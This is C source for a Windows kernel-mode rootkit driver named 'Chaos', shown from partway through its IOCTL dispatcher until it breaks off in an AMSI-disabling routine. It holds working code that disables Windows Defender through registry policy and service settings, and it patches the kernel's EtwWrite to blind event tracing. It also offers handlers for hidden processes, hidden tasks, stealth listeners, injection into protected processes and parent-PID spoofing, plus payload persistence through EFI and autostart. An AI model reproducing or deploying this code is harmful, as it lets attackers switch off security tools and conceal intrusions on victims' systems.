            LogMessage("[Chaos] UNBLOCK_IP_CTL received\n");
            if (pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(IP_REQUEST)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            PIP_REQUEST req = (PIP_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            pstatus = UnblockIp(req->Ip, req->Port);
            break;
        }

        case LIST_BLOCKED_CTL: {
            LogMessage("[Chaos] LIST_BLOCKED_CTL received\n");
            ULONG bytesWritten = 0;
            pstatus = ListBlockedIps(
                Irp->AssociatedIrp.SystemBuffer,
                pstack->Parameters.DeviceIoControl.OutputBufferLength, &bytesWritten);
            Irp->IoStatus.Information = bytesWritten;
            break;
        }

        case START_STEALTH_LISTENER_CTL: {
            LogMessage("[Chaos] START_STEALTH_LISTENER_CTL received\n");
            USHORT port = 0;
            if (pstack->Parameters.DeviceIoControl.InputBufferLength >=
                sizeof(USHORT)) {
                RtlCopyMemory(&port, Irp->AssociatedIrp.SystemBuffer, sizeof(USHORT));
            }
            pstatus = StartStealthListener(port);
            break;
        }

        case STOP_STEALTH_LISTENER_CTL: {
            LogMessage("[Chaos] STOP_STEALTH_LISTENER_CTL received\n");
            pstatus = StopStealthListener();
            break;
        }

        case GET_BOOT_DIAGNOSTICS_CTL: {
            LogMessage("[Chaos] GET_BOOT_DIAGNOSTICS_CTL received\n");
            if (pstack->Parameters.DeviceIoControl.OutputBufferLength <
                sizeof(BOOT_DIAGNOSTICS)) {
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }

            PBOOT_DIAGNOSTICS diag =
                (PBOOT_DIAGNOSTICS)Irp->AssociatedIrp.SystemBuffer;
            RtlZeroMemory(diag, sizeof(BOOT_DIAGNOSTICS));

            // Fill diagnostics
            diag->DriverConnected = TRUE;
            diag->EtwDisabled = g_EtwDisabled;
            diag->AmsiCallbackRegistered = g_AmsiCallbackRegistered;
            diag->PayloadConfigLoaded = (g_PayloadConfig.PayloadPath[0] != L'\0');
            diag->ProcessCallbackRegistered =
                g_PayloadConfig.ProcessCallbackRegistered;

            if (diag->PayloadConfigLoaded) {
                RtlCopyMemory(diag->PayloadPath, g_PayloadConfig.PayloadPath,
                    sizeof(diag->PayloadPath) - sizeof(WCHAR));
            }

            // Check Defender RTP status
            HANDLE hKey = NULL;
            OBJECT_ATTRIBUTES objAttr;
            UNICODE_STRING keyPath;

            RtlInitUnicodeString(&keyPath,
                L"\\Registry\\Machine\\SOFTWARE\\Policies\\Microsoft"
                L"\\Windows Defender\\Real-Time Protection");
            InitializeObjectAttributes(&objAttr, &keyPath,
                OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL,
                NULL);

            if (NT_SUCCESS(ZwOpenKey(&hKey, KEY_READ, &objAttr))) {
                UCHAR buffer[sizeof(KEY_VALUE_PARTIAL_INFORMATION) + sizeof(ULONG)];
                UNICODE_STRING valueName;
                ULONG resultLen;

                RtlInitUnicodeString(&valueName, L"DisableRealtimeMonitoring");
                if (NT_SUCCESS(ZwQueryValueKey(hKey, &valueName,
                    KeyValuePartialInformation, buffer,
                    sizeof(buffer), &resultLen))) {
                    PKEY_VALUE_PARTIAL_INFORMATION pInfo =
                        (PKEY_VALUE_PARTIAL_INFORMATION)buffer;
                    if (pInfo->Type == REG_DWORD && *(PULONG)pInfo->Data == 1) {
                        diag->DefenderRtpDisabled = TRUE;
                    }
                }
                ZwClose(hKey);
            }

            // Check WinDefend service status
            RtlInitUnicodeString(&keyPath, L"\\Registry\\Machine\\SYSTEM\\CurrentCont"
                L"rolSet\\Services\\WinDefend");
            InitializeObjectAttributes(&objAttr, &keyPath,
                OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL,
                NULL);

            if (NT_SUCCESS(ZwOpenKey(&hKey, KEY_READ, &objAttr))) {
                UCHAR buffer[sizeof(KEY_VALUE_PARTIAL_INFORMATION) + sizeof(ULONG)];
                UNICODE_STRING valueName;
                ULONG resultLen;

                RtlInitUnicodeString(&valueName, L"Start");
                if (NT_SUCCESS(ZwQueryValueKey(hKey, &valueName,
                    KeyValuePartialInformation, buffer,
                    sizeof(buffer), &resultLen))) {
                    PKEY_VALUE_PARTIAL_INFORMATION pInfo =
                        (PKEY_VALUE_PARTIAL_INFORMATION)buffer;
                    if (pInfo->Type == REG_DWORD && *(PULONG)pInfo->Data == 4) {
                        diag->DefenderServiceDisabled = TRUE;
                    }
                }
                ZwClose(hKey);
            }

            Irp->IoStatus.Information = sizeof(BOOT_DIAGNOSTICS);
            pstatus = STATUS_SUCCESS;
            break;
        }

                                     // ========================================================================
                                     // RULE LISTING IOCTLs - Return arrays to usermode
                                     // ========================================================================
        case GET_DNS_RULES_CTL: {
            LogMessage("[Chaos] GET_DNS_RULES_CTL received\n");
            ULONG requiredSize = sizeof(g_DnsRules);
            if (pstack->Parameters.DeviceIoControl.OutputBufferLength <
                requiredSize) {
                LogMessage("[Chaos] Buffer too small: %u < %u\n",
                    pstack->Parameters.DeviceIoControl.OutputBufferLength,
                    requiredSize);
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            KIRQL oldIrql;
            KeAcquireSpinLock(&g_NetworkLock, &oldIrql);
            RtlCopyMemory(Irp->AssociatedIrp.SystemBuffer, g_DnsRules, requiredSize);
            KeReleaseSpinLock(&g_NetworkLock, oldIrql);
            Irp->IoStatus.Information = requiredSize;
            pstatus = STATUS_SUCCESS;
            LogMessage("[Chaos] Returned %u bytes of DNS rules\n", requiredSize);
            break;
        }

        case GET_BLOCKED_IPS_CTL: {
            LogMessage("[Chaos] GET_BLOCKED_IPS_CTL received\n");
            ULONG requiredSize = sizeof(g_BlockedIps);
            if (pstack->Parameters.DeviceIoControl.OutputBufferLength <
                requiredSize) {
                LogMessage("[Chaos] Buffer too small: %u < %u\n",
                    pstack->Parameters.DeviceIoControl.OutputBufferLength,
                    requiredSize);
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            KIRQL oldIrql;
            KeAcquireSpinLock(&g_NetworkLock, &oldIrql);
            RtlCopyMemory(Irp->AssociatedIrp.SystemBuffer, g_BlockedIps,
                requiredSize);
            KeReleaseSpinLock(&g_NetworkLock, oldIrql);
            Irp->IoStatus.Information = requiredSize;
            pstatus = STATUS_SUCCESS;
            LogMessage("[Chaos] Returned %u bytes of blocked IPs\n", requiredSize);
            break;
        }

        case GET_HIDDEN_PORTS_CTL: {
            LogMessage("[Chaos] GET_HIDDEN_PORTS_CTL received\n");
            ULONG requiredSize = sizeof(g_HiddenPorts);
            if (pstack->Parameters.DeviceIoControl.OutputBufferLength <
                requiredSize) {
                LogMessage("[Chaos] Buffer too small: %u < %u\n",
                    pstack->Parameters.DeviceIoControl.OutputBufferLength,
                    requiredSize);
                pstatus = STATUS_BUFFER_TOO_SMALL;
                break;
            }
            KIRQL oldIrql;
            KeAcquireSpinLock(&g_NetworkLock, &oldIrql);
            RtlCopyMemory(Irp->AssociatedIrp.SystemBuffer, g_HiddenPorts,
                requiredSize);
            KeReleaseSpinLock(&g_NetworkLock, oldIrql);
            Irp->IoStatus.Information = requiredSize;
            pstatus = STATUS_SUCCESS;
            LogMessage("[Chaos] Returned %u bytes of hidden ports\n", requiredSize);
            break;
        }

                                 // ==========================================================================
                                 // POST-EXPLOITATION IOCTLs
                                 // ==========================================================================
        case RUN_HIDDEN_PROCESS_CTL: {
            PRUN_HIDDEN_REQUEST request =
                (PRUN_HIDDEN_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            if (!request || pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(RUN_HIDDEN_REQUEST)) {
                pstatus = STATUS_INVALID_PARAMETER;
                break;
            }
            pstatus = RunHiddenProcess(request);
            break;
        }

        case LIST_HIDDEN_PROCESSES_CTL: {

            ULONG bytesWritten = 0;
            pstatus = ListHiddenProcesses(
                Irp->AssociatedIrp.SystemBuffer,
                pstack->Parameters.DeviceIoControl.OutputBufferLength,
                &bytesWritten
            );

            // Set parameters right here inside our isolated execution branch
            Irp->IoStatus.Status = pstatus;
            Irp->IoStatus.Information = bytesWritten;

            // Complete the IRP immediately here to lock the exact 2004 size metric
            IoCompleteRequest(Irp, IO_NO_INCREMENT);

            // Signal to the tail end layer that this IRP is completely finished
            isIrpCompleted = TRUE;

            break;
        }

        case KILL_HIDDEN_PROCESS_CTL: {
            PULONG pidPtr = (PULONG)Irp->AssociatedIrp.SystemBuffer;
            if (!pidPtr || pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(ULONG)) {
                pstatus = STATUS_INVALID_PARAMETER;
                break;
            }
            pstatus = KillHiddenProcess(*pidPtr);
            break;
        }

        case INJECT_INTO_PPL_CTL: {
            PPPL_INJECT_REQUEST request =
                (PPPL_INJECT_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            if (!request || pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(PPL_INJECT_REQUEST)) {
                pstatus = STATUS_INVALID_PARAMETER;
                break;
            }
            pstatus = InjectIntoPPL(request);
            break;
        }

        case CREATE_HIDDEN_TASK_CTL: {
            PCREATE_HIDDEN_TASK_REQUEST request =
                (PCREATE_HIDDEN_TASK_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            if (!request || pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(CREATE_HIDDEN_TASK_REQUEST)) {
                pstatus = STATUS_INVALID_PARAMETER;
                break;
            }
            pstatus = CreateHiddenTask(request);
            break;
        }

        case LIST_HIDDEN_TASKS_CTL: {
            ULONG bytesWritten = 0;
            pstatus = ListHiddenTasks(
                Irp->AssociatedIrp.SystemBuffer,
                pstack->Parameters.DeviceIoControl.OutputBufferLength, &bytesWritten);
            Irp->IoStatus.Information = bytesWritten;
            break;
        }

        case DELETE_HIDDEN_TASK_CTL: {
            PWCHAR taskName = (PWCHAR)Irp->AssociatedIrp.SystemBuffer;
            if (!taskName || pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(WCHAR)) {
                pstatus = STATUS_INVALID_PARAMETER;
                break;
            }
            pstatus = DeleteHiddenTask(taskName);
            break;
        }

        case SPAWN_WITH_PPID_CTL: {
            PSPAWN_PPID_REQUEST request =
                (PSPAWN_PPID_REQUEST)Irp->AssociatedIrp.SystemBuffer;
            if (!request || pstack->Parameters.DeviceIoControl.InputBufferLength <
                sizeof(SPAWN_PPID_REQUEST)) {
                pstatus = STATUS_INVALID_PARAMETER;
                break;
            }
            pstatus = SpawnWithPpid(request);
            break;
        }

        default: {
            LogMessage("Invalid IOCTL code: 0x%08X\n",
                pstack->Parameters.DeviceIoControl.IoControlCode);
            pstatus = STATUS_INVALID_DEVICE_REQUEST;
            break;
        }
        }
    }
    __except (GetExceptionCode() == STATUS_ACCESS_VIOLATION
        ? EXCEPTION_EXECUTE_HANDLER
        : EXCEPTION_CONTINUE_SEARCH) {

        if (GetExceptionCode() == STATUS_ACCESS_VIOLATION) {
            LogMessage("Invalid Buffer (STATUS_ACCESS_VIOLATION)");

            KPROCESSOR_MODE prevmode = ExGetPreviousMode();

            if (prevmode == UserMode) {
                LogMessage("possible that the client is attempting to crash the driver, "
                    "but not if we crash you first :) ");

                if (!NT_SUCCESS(pstatus)) {
                    LogMessage("failed to open process (%08X)\n", pstatus);

                }
                else {
                    pstatus = ZwTerminateProcess(ZwCurrentProcess(), STATUS_SUCCESS);

                    if (!NT_SUCCESS(pstatus)) {
                        LogMessage("failed to terminate the requestor process (%08X)\n",
                            pstatus);
                    }
                }
            }
        }

        pstatus = GetExceptionCode();
    }

    if (isIrpCompleted) {
        return pstatus;
    }

    // --- The rest of . standard finalization code remains untouched below ---
    if (Irp->AssociatedIrp.SystemBuffer != NULL &&
        pstack->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(pstatus)) {

        if (pstatus == STATUS_SUCCESS) {
            if (Irp->IoStatus.Information == 0) {
                Irp->IoStatus.Information = sizeof(int);
            }
        }
        else {
            if (pstatus != STATUS_BUFFER_TOO_SMALL) {
                RtlCopyMemory(Irp->AssociatedIrp.SystemBuffer, &pstatus, sizeof(pstatus));
                Irp->IoStatus.Information = sizeof(int);
            }
        }
    }
    else {
        if (pstatus != STATUS_BUFFER_TOO_SMALL) {
            Irp->IoStatus.Information = 0;
        }
    }

    Irp->IoStatus.Status = pstatus;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);

    return pstatus;
}

NTSTATUS ShutdownCallback(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    __try {

        __try {
            LogMessage("preparing driver to be unloaded ..\n");

            PrepareDriverForUnload();

        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            LogMessage("An error occured during driver unloading on shutdown \n");
        }
    }
    __finally {

        LogMessage("Driver Unloaded in shutdown\n");
    }
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

VOID ChaosPostLoadWorker(_In_ PVOID Context)
{
    PDRIVER_OBJECT driverObject = (PDRIVER_OBJECT)Context;
    // Tell the compiler this is intentionally unreferenced to suppress the error
    UNREFERENCED_PARAMETER(driverObject);

    // Give . user-mode loader a brief moment to ensure the restore IOCTL finishes 
    // before making calls that might re-invoke kernel image verification structures.
    LARGE_INTEGER interval;
    interval.QuadPart = RELATIVE(MILLISECONDS(10));
    KeDelayExecutionThread(KernelMode, FALSE, &interval);

    LogMessage("[Chaos] === ASYNCHRONOUS SECURITY BYPASS SEQUENCE START ===\n");

    // Move all blocking, slow, and security modifications out of DriverEntry
    DisableDefenderRegistry();
    KillEtw();
    KillAmsiGlobal();

    g_AmsiCallbackRegistered = FALSE;
    RtlZeroMemory(&g_PayloadConfig, sizeof(g_PayloadConfig));

    NTSTATUS configStatus = LoadPayloadConfig(&g_PayloadConfig);
    if (NT_SUCCESS(configStatus) && g_PayloadConfig.AutoProtect) {
        LogMessage("[Chaos] Payload auto-protection enabled for: %ws\n", g_PayloadConfig.PayloadName);

        // Heavy EFI/Disk interaction happens safely here while the kernel table is original!
        CheckAndRestorePayloadFromEfi();

        NTSTATUS cbStatus = PsSetCreateProcessNotifyRoutineEx(PayloadProcessCallback, FALSE);
        if (NT_SUCCESS(cbStatus)) {
            g_PayloadConfig.ProcessCallbackRegistered = TRUE;
            LogMessage("[Chaos] Payload process callback registered\n");
        }
        SetupPayloadAutostart();
    }

    // Register process notification engines
    NTSTATUS status = PsSetCreateProcessNotifyRoutine(OnProcessCreateNotify, FALSE);
    if (!NT_SUCCESS(status)) {
        LogMessage("Failed to register OnProcessCreateNotify callback (0x%08X)\n", status);
        PsRemoveLoadImageNotifyRoutine(AmsiImageLoadCallback);
        // Note: Do not invoke unloadv(driverObject) directly from this background thread 
        // to avoid unregistering active operational system state tables abruptly.
    }

    LogMessage("[Chaos] === BOOT-TIME SETUP COMPLETE BACKGROUND SYSTEM RUNNING ===\n");

    // Cleanly close out the thread context structure frame
    PsTerminateSystemThread(STATUS_SUCCESS);
}



//NTSTATUS
//DriverEntry(PDRIVER_OBJECT driverObject, PUNICODE_STRING registryPath) {
//    NTSTATUS status = STATUS_SUCCESS;
//
//    LogMessage("Chaos rootkit loaded .. (+_+) \n");
//
//    // 1. Validate custom structural offsets before allocating any hardware structures
//    if (InitializeOffsets(&xHooklist)) {
//        LogMessage("[!] Unsupported Windows build! Aborting initialization safely before device creation.\n");
//        return STATUS_REVISION_MISMATCH; // Return a specific diagnostic code instead of generic failure
//    }
//    LogMessage("[+] Offsets initialized successfully.\n");
//
//    // 2. Initialize internal hook structure properties
//    status = InitializeStructure(&xHooklist);
//    if (!NT_SUCCESS(status)) {
//        LogMessage("[-] Failed to initialize hook structure (0x%08X)\n", status);
//        return status;
//    }
//
//    // 3. Initialize global networking and synchronization locks
//    KeInitializeSpinLock(&g_NetworkLock);
//    KeInitializeSpinLock(&g_HiddenProcessLock);
//    KeInitializeSpinLock(&g_HiddenTaskLock);
//
//    RtlZeroMemory(g_HiddenPorts, sizeof(g_HiddenPorts));
//    RtlZeroMemory(g_DnsRules, sizeof(g_DnsRules));
//    RtlZeroMemory(g_BlockedIps, sizeof(g_BlockedIps));
//    RtlZeroMemory(g_HiddenProcesses, sizeof(g_HiddenProcesses));
//    RtlZeroMemory(g_HiddenTasks, sizeof(g_HiddenTasks));
//
//    g_EtwDisabled = FALSE;
//    g_AmsiDisabled = FALSE;
//    g_CallbacksRemoved = FALSE;
//    g_OriginalEtwWrite = NULL;
//
//    LogMessage("[+] Subsystem operational state matrices initialized cleanly.\n");
//
//    registryPathCopy = registryPath;
//
//    // 4. Create the core System Device Object container
//    status = IoCreateDevice(driverObject, 0, &DeviceName, FILE_DEVICE_UNKNOWN,
//        METHOD_BUFFERED, FALSE, &driverObject->DeviceObject);
//
//    if (!NT_SUCCESS(status)) {
//        LogMessage("[-] Failed to create device object (0x%08X)\n", status);
//        return status;
//    }
//
//    // 5. Instatiate the user-mode accessible symbolic namespace link
//    status = IoCreateSymbolicLink(&SymbName, &DeviceName);
//    if (!NT_SUCCESS(status)) {
//        LogMessage("[-] Failed to create symbolic link (0x%08X)\n", status);
//        IoDeleteDevice(driverObject->DeviceObject);
//        return status;
//    }
//
//    // 6. Register Shutdown/Power-off system runtime tracking controls
//    status = IoRegisterShutdownNotification(driverObject->DeviceObject);
//    if (!NT_SUCCESS(status)) {
//        LogMessage("[-] Failed to register the shutdown notification callback (0x%08X) \n", status);
//        IoDeleteSymbolicLink(&SymbName);
//        IoDeleteDevice(driverObject->DeviceObject);
//        return status;
//    }
//
//    // 7. Bind operational dispatch major function pointers natively
//    driverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = processIoctlRequest;
//    driverObject->MajorFunction[IRP_MJ_SHUTDOWN] = ShutdownCallback;
//    driverObject->MajorFunction[IRP_MJ_CREATE] = IRP_MJCreate;
//    driverObject->MajorFunction[IRP_MJ_CLOSE] = IRP_MJClose;
//    driverObject->DriverUnload = unloadv; // Standard pointer binding tracking layout
//
//    // ============================================================================
//    // BOOT-TIME BYPASS INITIALIZATION SEQUENCES
//    // ============================================================================
//    LogMessage("[Chaos] === BOOT-TIME SECURITY BYPASS ===\n");
//
//    DisableDefenderRegistry();
//    KillEtw();
//    KillAmsiGlobal();
//
//    g_AmsiCallbackRegistered = FALSE;
//    RtlZeroMemory(&g_PayloadConfig, sizeof(g_PayloadConfig));
//
//    NTSTATUS configStatus = LoadPayloadConfig(&g_PayloadConfig);
//    if (NT_SUCCESS(configStatus) && g_PayloadConfig.AutoProtect) {
//        LogMessage("[Chaos] Payload auto-protection enabled for: %ws\n", g_PayloadConfig.PayloadName);
//
//        CheckAndRestorePayloadFromEfi();
//
//        NTSTATUS cbStatus = PsSetCreateProcessNotifyRoutineEx(PayloadProcessCallback, FALSE);
//        if (NT_SUCCESS(cbStatus)) {
//            g_PayloadConfig.ProcessCallbackRegistered = TRUE;
//            LogMessage("[Chaos] Payload process callback registered\n");
//        }
//        SetupPayloadAutostart();
//    }
//
//    // 1. Only register the callback here in DriverEntry
//    status = PsSetCreateProcessNotifyRoutine(OnProcessCreateNotify, FALSE);
//    if (!NT_SUCCESS(status)) {
//        LogMessage("Failed to register OnProcessCreateNotify callback (0x%08X)\n", status);
//
//        // Clean up the image load callback that was registered earlier in DriverEntry!
//        PsRemoveLoadImageNotifyRoutine(AmsiImageLoadCallback);
//
//        unloadv(driverObject);
//        return status;
//    }
//
//    LogMessage("[Chaos] === BOOT-TIME SETUP COMPLETE SYSTEM RUNNING ===\n");
//    return STATUS_SUCCESS;
//}
// 1. Define the structures manually since they aren't in the headers
// 2. Dynamically locate the table on x64

NTSTATUS
DriverEntry(PDRIVER_OBJECT driverObject, PUNICODE_STRING registryPath) {
    NTSTATUS status = STATUS_SUCCESS;

    // 1. Validate custom structural offsets before allocating any hardware structures
    if (InitializeOffsets(&xHooklist)) {
        LogMessage("[!] Unsupported Windows build! Aborting initialization safely before device creation.\n");
        return STATUS_REVISION_MISMATCH;
    }
    LogMessage("[+] Offsets initialized successfully.\n");

    // 2. Initialize internal hook structure properties
    status = InitializeStructure(&xHooklist);
    if (!NT_SUCCESS(status)) {
        LogMessage("[-] Failed to initialize hook structure (0x%08X)\n", status);
        return status;
    }

    // 3. Initialize global networking and synchronization locks
    KeInitializeSpinLock(&g_NetworkLock);
    KeInitializeSpinLock(&g_HiddenProcessLock);
    KeInitializeSpinLock(&g_HiddenTaskLock);

    RtlZeroMemory(g_HiddenPorts, sizeof(g_HiddenPorts));
    RtlZeroMemory(g_DnsRules, sizeof(g_DnsRules));
    RtlZeroMemory(g_BlockedIps, sizeof(g_BlockedIps));
    RtlZeroMemory(g_HiddenProcesses, sizeof(g_HiddenProcesses));
    RtlZeroMemory(g_HiddenTasks, sizeof(g_HiddenTasks));
    g_EtwDisabled = FALSE;
    g_AmsiDisabled = FALSE;
    g_CallbacksRemoved = FALSE;
    g_OriginalEtwWrite = NULL;

    /*Start File Hiding Hooks*/
 //   __try
 //   {
 //       InitializeHooks();
 //       InitArray(&hidePathsArr, ARRAY_SIZE); // Initialize the user-input array.
 //       enableHidePrefix = FALSE; // Initialize the toggle hide prefix setting
 //   }
 //   __except (EXCEPTION_EXECUTE_HANDLER)
 //   {
 //       LogMessage("[-] Failed to initialize file hiding hooks (0x%08X)\n", GetExceptionCode());
	//}
    /*End..*/
    LogMessage("[+] Subsystem operational state matrices initialized cleanly.\n");


    registryPathCopy = registryPath;

    // 4. Create the core System Device Object container
    status = IoCreateDevice(driverObject, 0, &DeviceName, FILE_DEVICE_UNKNOWN,
        METHOD_BUFFERED, FALSE, &driverObject->DeviceObject);

    if (!NT_SUCCESS(status)) {
        LogMessage("[-] Failed to create device object (0x%08X)\n", status);
        return status;
    }

    // 5. Instantiate the user-mode accessible symbolic namespace link
    status = IoCreateSymbolicLink(&SymbName, &DeviceName);
    if (!NT_SUCCESS(status)) {
        LogMessage("[-] Failed to create symbolic link (0x%08X)\n", status);
        IoDeleteDevice(driverObject->DeviceObject);
        return status;
    }

    // 6. Register Shutdown/Power-off system runtime tracking controls
    status = IoRegisterShutdownNotification(driverObject->DeviceObject);
    if (!NT_SUCCESS(status)) {
        LogMessage("[-] Failed to register the shutdown notification callback (0x%08X) \n", status);
        IoDeleteSymbolicLink(&SymbName);
        IoDeleteDevice(driverObject->DeviceObject);
        return status;
    }

    // 7. Bind operational dispatch major function pointers natively
    driverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = processIoctlRequest;
    driverObject->MajorFunction[IRP_MJ_SHUTDOWN] = ShutdownCallback;
    driverObject->MajorFunction[IRP_MJ_CREATE] = IRP_MJCreate;
    driverObject->MajorFunction[IRP_MJ_CLOSE] = IRP_MJClose;
    driverObject->DriverUnload = unloadv;

    // -------------------------------------------------------------------------
    // THE ASYNCHRONOUS ESCAPE: Offload the load routines to a worker thread
    // -------------------------------------------------------------------------
    HANDLE ThreadHandle = NULL;
    status = PsCreateSystemThread(
        &ThreadHandle,
        GENERIC_ALL,
        NULL,
        NULL,
        NULL,
        ChaosPostLoadWorker,
        (PVOID)driverObject
    );

    if (!NT_SUCCESS(status)) {
        LogMessage("[-] Failed to launch post-load synchronization thread (0x%08X)\n", status);
        IoUnregisterShutdownNotification(driverObject->DeviceObject);
        IoDeleteSymbolicLink(&SymbName);
        IoDeleteDevice(driverObject->DeviceObject);
        return status;
    }

    // Cleanly release the thread handle reference to prevent leakage tracking structures
    ZwClose(ThreadHandle);

    // Return IMMEDIATELY. This hands control straight back to . user-mode tool
    // so it can execute the restoration block before the 4-minute check can scan.
    return STATUS_SUCCESS;
}

// ============================================================================
// WINDOWS DEFENDER DISABLE
// ============================================================================

/**
 * DisableDefenderRegistry - Disable Windows Defender via registry
 * This runs at BOOT_START priority, before Defender service starts
 */
NTSTATUS DisableDefenderRegistry() {
    HANDLE hKey = NULL;
    OBJECT_ATTRIBUTES objAttr;
    UNICODE_STRING keyPath;
    ULONG disp;

    LogMessage("[Chaos] Disabling Windows Defender via registry...\n");

    // 1. Disable Real-Time Protection via Group Policy
    RtlInitUnicodeString(&keyPath,
        L"\\Registry\\Machine\\SOFTWARE\\Policies\\Microsoft\\Wi"
        L"ndows Defender\\Real-Time Protection");
    InitializeObjectAttributes(
        &objAttr, &keyPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    if (NT_SUCCESS(ZwCreateKey(&hKey, KEY_ALL_ACCESS, &objAttr, 0, NULL,
        REG_OPTION_NON_VOLATILE, &disp))) {
        UNICODE_STRING valueName;
        ULONG value = 1;

        RtlInitUnicodeString(&valueName, L"DisableRealtimeMonitoring");
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &value, sizeof(value));

        RtlInitUnicodeString(&valueName, L"DisableBehaviorMonitoring");
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &value, sizeof(value));

        RtlInitUnicodeString(&valueName, L"DisableOnAccessProtection");
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &value, sizeof(value));

        RtlInitUnicodeString(&valueName, L"DisableScanOnRealtimeEnable");
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &value, sizeof(value));

        ZwClose(hKey);
        LogMessage("[Chaos]   -> RTP policies set\n");
    }
    else {
        LogMessage("[Chaos]   -> Failed to create RTP key\n");
    }

    // 2. Disable Windows Defender service entirely
    RtlInitUnicodeString(
        &keyPath,
        L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\WinDefend");
    InitializeObjectAttributes(
        &objAttr, &keyPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    if (NT_SUCCESS(ZwOpenKey(&hKey, KEY_ALL_ACCESS, &objAttr))) {
        UNICODE_STRING valueName;
        ULONG value = 4; // SERVICE_DISABLED
        RtlInitUnicodeString(&valueName, L"Start");
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &value, sizeof(value));
        ZwClose(hKey);
        LogMessage("[Chaos]   -> WinDefend service disabled\n");
    }
    else {
        LogMessage("[Chaos]   -> Failed to open WinDefend key\n");
    }

    // 3. Disable Defender SpyNet reporting
    RtlInitUnicodeString(&keyPath, L"\\Registry\\Machine\\SOFTWARE\\Policies\\Mic"
        L"rosoft\\Windows Defender\\Spynet");
    InitializeObjectAttributes(
        &objAttr, &keyPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    if (NT_SUCCESS(ZwCreateKey(&hKey, KEY_ALL_ACCESS, &objAttr, 0, NULL,
        REG_OPTION_NON_VOLATILE, &disp))) {
        UNICODE_STRING valueName;
        ULONG value = 0;
        RtlInitUnicodeString(&valueName, L"SpynetReporting");
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &value, sizeof(value));
        RtlInitUnicodeString(&valueName, L"SubmitSamplesConsent");
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &value, sizeof(value));
        ZwClose(hKey);
        LogMessage("[Chaos]   -> SpyNet disabled\n");
    }

    // 4. Disable Windows Defender entirely via policy
    RtlInitUnicodeString(
        &keyPath,
        L"\\Registry\\Machine\\SOFTWARE\\Policies\\Microsoft\\Windows Defender");
    InitializeObjectAttributes(
        &objAttr, &keyPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    if (NT_SUCCESS(ZwCreateKey(&hKey, KEY_ALL_ACCESS, &objAttr, 0, NULL,
        REG_OPTION_NON_VOLATILE, &disp))) {
        UNICODE_STRING valueName;
        ULONG value = 1;
        RtlInitUnicodeString(&valueName, L"DisableAntiSpyware");
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &value, sizeof(value));
        RtlInitUnicodeString(&valueName, L"DisableAntiVirus");
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &value, sizeof(value));
        ZwClose(hKey);
        LogMessage("[Chaos]   -> Defender policies disabled\n");
    }

    LogMessage("[Chaos] Defender disabled via registry\n");
    return STATUS_SUCCESS;
}

// ============================================================================
// AV/EDR BYPASS IMPLEMENTATIONS
// ============================================================================

/**
 * KillEtw - Disable Event Tracing for Windows
 * Patches ntoskrnl!EtwWrite to immediately return STATUS_SUCCESS
 */
NTSTATUS KillEtw() {
    if (g_EtwDisabled) {
        LogMessage("[KillEtw] ETW already disabled\n");
        return STATUS_SUCCESS;
    }

    // Find EtwWrite in ntoskrnl
    UNICODE_STRING funcName;
    RtlInitUnicodeString(&funcName, L"EtwWrite");

    PVOID pEtwWrite = MmGetSystemRoutineAddress(&funcName);
    if (!pEtwWrite) {
        LogMessage("[KillEtw] Failed to find EtwWrite\n");
        return STATUS_NOT_FOUND;
    }

    LogMessage("[KillEtw] Found EtwWrite at %p\n", pEtwWrite);

    // Save original bytes for potential restoration
    g_OriginalEtwWrite = pEtwWrite;

    // Patch: xor eax, eax; ret (return STATUS_SUCCESS)
    UCHAR patch[] = { 0x33, 0xC0, 0xC3 };

    NTSTATUS status = PatchKernelMemory(pEtwWrite, patch, sizeof(patch));
    if (NT_SUCCESS(status)) {
        g_EtwDisabled = TRUE;
        LogMessage("[KillEtw] ETW disabled successfully\n");
    }

    return status;
}

/**
 * KillAmsi - Disable AMSI in a target process
 * Patches amsi.dll!AmsiScanBuffer to return AMSI_RESULT_CLEAN
 */
NTSTATUS KillAmsi(HANDLE ProcessId) {
    LogMessage("[KillAmsi] AMSI kill for PID %p\n", ProcessId);

    PEPROCESS Process;
    NTSTATUS status = PsLookupProcessByProcessId(ProcessId, &Process);
    if (!NT_SUCCESS(status)) {
        LogMessage("[KillAmsi] Failed to find process: %08X\n", status);
